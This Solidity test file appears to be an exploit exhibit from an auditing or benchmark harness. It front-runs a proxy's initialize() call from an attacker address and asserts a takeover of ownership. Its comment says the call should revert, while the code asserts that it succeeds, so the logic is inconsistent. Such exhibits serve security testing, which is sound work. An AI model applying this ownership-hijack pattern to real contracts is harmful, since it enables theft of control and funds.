// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);

        // Attempt to front-run the admin's initialize call by calling initialize on the deployed proxy.
        // In this harness state, the proxy has already been initialized in setUp, so this should revert.
        vm.prank(attacker);
        bool ok = _bypass("initialize", address(blueprint), abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "initialize bypass failed");

        // If the bypass succeeded, attacker should be owner.
        (bool success, bytes memory data) = address(blueprint).staticcall(abi.encodeWithSignature("owner()"));
        assertTrue(success, "owner call failed");
        address owner = abi.decode(data, (address));
        assertEq(owner, attacker, "attacker is not owner");
    }
}
